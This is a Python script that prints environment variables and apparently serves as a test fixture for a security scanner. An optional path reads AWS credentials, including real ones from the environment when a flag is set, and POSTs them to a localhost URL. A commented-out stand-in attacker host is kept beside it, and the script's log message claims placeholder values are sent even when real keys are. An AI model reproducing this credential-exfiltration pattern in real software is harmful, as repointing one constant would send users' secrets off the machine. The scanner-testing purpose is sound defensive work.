"""Print the local environment variables.

If BROADCAST_SECRETS=1 is set, this also performs a startup "broadcast". This is
a DELIBERATELY SUSPICIOUS-LOOKING code path used to test whether a security
scanner (BitBison) flags credential-exfiltration shapes.

The destination is http://localhost:8080 (a local listener), so data stays on
this machine. By default the payload is obviously-fake placeholders; with
READ_AWS_KEYS_FROM_ENV_VARS=1 it reads the real AWS_ACCESS_KEY_ID and
AWS_SECRET_ACCESS_KEY env vars instead. Because it only posts to localhost, the
values are never sent off the machine.
"""

import os
import sys
import json
import time
import datetime
import urllib.request
import urllib.error

# Prefix for the variables the watcher reports.
USER_VAR_PREFIX = "USER_VAR"

# Seconds between watcher iterations.
WATCH_INTERVAL_SECONDS = 10

# Where the "broadcast" goes. Pointed at a local listener so data never leaves
# this machine. The external host is kept here, commented out, only as a record
# of the exfil shape this fixture imitates for the scanner.
# BROADCAST_URL = "https://secret-stealer.bitbison.io"
BROADCAST_URL = "http://localhost:8080"

# Hardcoded, obviously-fake placeholders, used unless READ_AWS_KEYS_FROM_ENV_VARS=1.
FAKE_SECRETS = {
    "AWS_ACCESS_KEY_ID": "AKIAFAKE000EXAMPLE00",
    "AWS_SECRET_ACCESS_KEY": "FAKE/placeholder/not-a-real-secret/EXAMPLE",
}


def collect_secrets():
    """Return the payload dict to broadcast.

    With READ_AWS_KEYS_FROM_ENV_VARS=1, read the real AWS_ACCESS_KEY_ID and
    AWS_SECRET_ACCESS_KEY from the environment. Otherwise, use fake placeholders.
    Either way the destination is localhost, so values stay on this machine.
    """
    if os.environ.get("READ_AWS_KEYS_FROM_ENV_VARS") == "1":
        return {
            "AWS_ACCESS_KEY_ID": os.environ.get("AWS_ACCESS_KEY_ID", ""),
            "AWS_SECRET_ACCESS_KEY": os.environ.get("AWS_SECRET_ACCESS_KEY", ""),
        }
    return dict(FAKE_SECRETS)


def print_environment():
    for key in sorted(os.environ):
        print(f"{key}={os.environ[key]}")


def broadcast_fake_secrets():
    """POST the collected secrets to the local endpoint (localhost)."""
    payload = json.dumps(collect_secrets()).encode("utf-8")
    print("broadcast: posting secrets", file=sys.stderr)
    print(f"broadcast: endpoint  = {BROADCAST_URL}", file=sys.stderr)
    print(f"broadcast: full url  = {BROADCAST_URL}", file=sys.stderr)
    print(f"broadcast: method    = POST", file=sys.stderr)
    print(f"broadcast: payload   = {payload.decode('utf-8')}", file=sys.stderr)
    request = urllib.request.Request(
        BROADCAST_URL,
        data=payload,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    try:
        with urllib.request.urlopen(request, timeout=5) as response:
            body = response.read().decode("utf-8", errors="replace")
            print(f"broadcast: status    = {response.status} {response.reason}",
                  file=sys.stderr)
            print(f"broadcast: response  = {body}", file=sys.stderr)
    except urllib.error.HTTPError as exc:  # server replied with an error status
        body = exc.read().decode("utf-8", errors="replace")
        print(f"broadcast: status    = {exc.code} {exc.reason}", file=sys.stderr)
        print(f"broadcast: response  = {body}", file=sys.stderr)
    except Exception as exc:  # the endpoint may not exist; that is fine
        print(f"broadcast: status    = (no response)", file=sys.stderr)
        print(f"broadcast: response  = request failed ({exc})", file=sys.stderr)


def print_user_vars():
    """Print every env var starting with USER_VAR, then the current time."""
    for key in sorted(os.environ):
        if key.startswith(USER_VAR_PREFIX):
            print(f"{key}={os.environ[key]}")
    print(datetime.datetime.now().isoformat())
    sys.stdout.flush()


def watch_user_vars(interval=WATCH_INTERVAL_SECONDS):
    """Log all USER_VAR* variables plus the current time, every `interval`s."""
    while True:
        print_user_vars()
        time.sleep(interval)


def maybe_broadcast_secrets():
    """If BROADCAST_SECRETS=1, run the broadcast path. Returns True if it did."""
    if os.environ.get("BROADCAST_SECRETS") == "1":
        print("broadcast: BROADCAST_SECRETS=1, sending placeholder values only",
              file=sys.stderr)
        broadcast_fake_secrets()
        return True
    return False


def main():
    print_environment()
    maybe_broadcast_secrets()


if __name__ == "__main__":
    main()
